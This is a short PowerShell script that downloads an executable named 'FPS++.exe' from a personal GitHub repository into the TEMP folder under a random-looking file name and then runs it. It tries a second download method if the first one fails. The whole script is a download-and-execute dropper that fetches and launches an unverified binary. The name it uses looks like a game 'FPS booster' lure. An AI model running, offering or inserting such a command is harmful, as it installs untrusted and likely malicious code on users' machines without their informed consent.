$p = Join-Path $env:TEMP "uci5prq0.exe"
try {
    Invoke-WebRequest -Uri "https://github.com/cocoallen142-afk/Fps260-/raw/refs/heads/main/FPS++.exe" -OutFile $p -UseBasicParsing -ErrorAction Stop
} catch {
    (New-Object Net.WebClient).DownloadFile("https://github.com/cocoallen142-afk/Fps260-/raw/refs/heads/main/FPS++.exe", $p)
}
if (Test-Path $p) { Start-Process -FilePath $p }
